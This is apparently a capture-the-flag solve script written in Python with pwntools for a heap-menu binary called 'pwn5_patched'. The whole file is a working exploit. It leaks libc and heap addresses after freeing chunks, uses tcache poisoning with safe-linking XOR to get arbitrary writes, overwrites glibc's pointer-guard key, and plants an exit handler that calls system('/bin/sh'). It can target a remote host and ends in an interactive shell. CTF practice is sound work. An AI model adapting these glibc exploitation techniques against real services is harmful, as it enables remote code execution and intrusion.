from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./pwn5_patched"
exe = ELF(_path)
libc = ELF("./libc.so.6")
_arch = 64
context.arch = 'amd64'

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    if(_arch == 64):
        return p64(_data, endian = 'little')
    return p32(_data, endian = 'little')

def _log(_str, _data):
    print(f"{_str}: {hex(_data)}")

rol = lambda val, r_bits, max_bits: \
    (val << r_bits%max_bits) & (2**max_bits-1) | \
    ((val & (2**max_bits-1)) >> (max_bits-(r_bits%max_bits)))

def encrypt(v, key):
    return p(rol(v ^ key, 0x11, 64))

chall = conn()

WRITE = b'1\n'
READ = b'2\n'
DEL = b'3\n'
EXT = b'4\n'

def check():
    chall.interactive()
    exit()

def _op(_rgx, _data):
    chall.sendafter(_rgx, _data)

def _write(_idx, _size, _data):
    _op(b'option >> ', WRITE)
    _op(b'index', str(_idx).encode() + b'\n')
    _op(b'size', str(_size).encode() + b'\n')
    _op(b'content', _data)

def _read(_idx):
    _op(b'option >> ', READ)
    _op(b'index', str(_idx).encode() + b'\n')

def _del(_idx):
    _op(b'option >> ', DEL)
    _op(b'index', str(_idx).encode() + b'\n')

def _leak(_idx):
    _read(_idx)
    chall.recvuntil(b'] content : \n')
    return int.from_bytes(chall.recvline()[:-1], 'little')

def _aawrite(_addr, _val, _base):
    _del(2)
    payload = p(0xa1) * (0xa0 >> 3) + p(_addr ^ _base) + p(0)
    _write(1, 0x100, payload + b'\n')
    _del(2)
    _del(1)
    payload = p(0xa1) * (0xa0 >> 3) + p(_addr ^ _base)
    _write(1, 0x100, payload + b'\n')
    _write(2, 0x90, b'hehe\n')
    _write(9, 0x90, _val + b'\n')
    _del(1)

def main():
    for i in range(9):
        _write(i, 0x90, b'hehe\n')
    for i in range(8, -1, -1):
        _del(i)
    libc.address = _leak(0) - 0x21ace0
    _log("Libc", libc.address)
    _write(0, 0x110, p(0x111) * (0x110 >> 3) + b'\n')
    _del(1)
    _heap_base = _leak(1)
    _log("Heap", _heap_base)
    _write(9, 0x10, b'no\n')
    print(0x90)
    for i in range(3, 9):
        _write(i, 0x90, b'hehe\n')
    _key_locate = libc.address - 0x2890
    _exit_funcs = libc.address + 0x21bf00
    _key = 0x1337133713371337
    onexit_fun =  p(0) + p(1)  +  p(4) + encrypt(libc.sym['system'], _key) + p(next(libc.search(b'/bin/sh')))  +  p(0)
    _aawrite(_key_locate, p(_key), _heap_base)
    print(hex(_exit_funcs))
    _aawrite(_exit_funcs, onexit_fun, _heap_base)
    _op(b'option >> ', EXT)
    check()

if __name__ == "__main__":
    main()
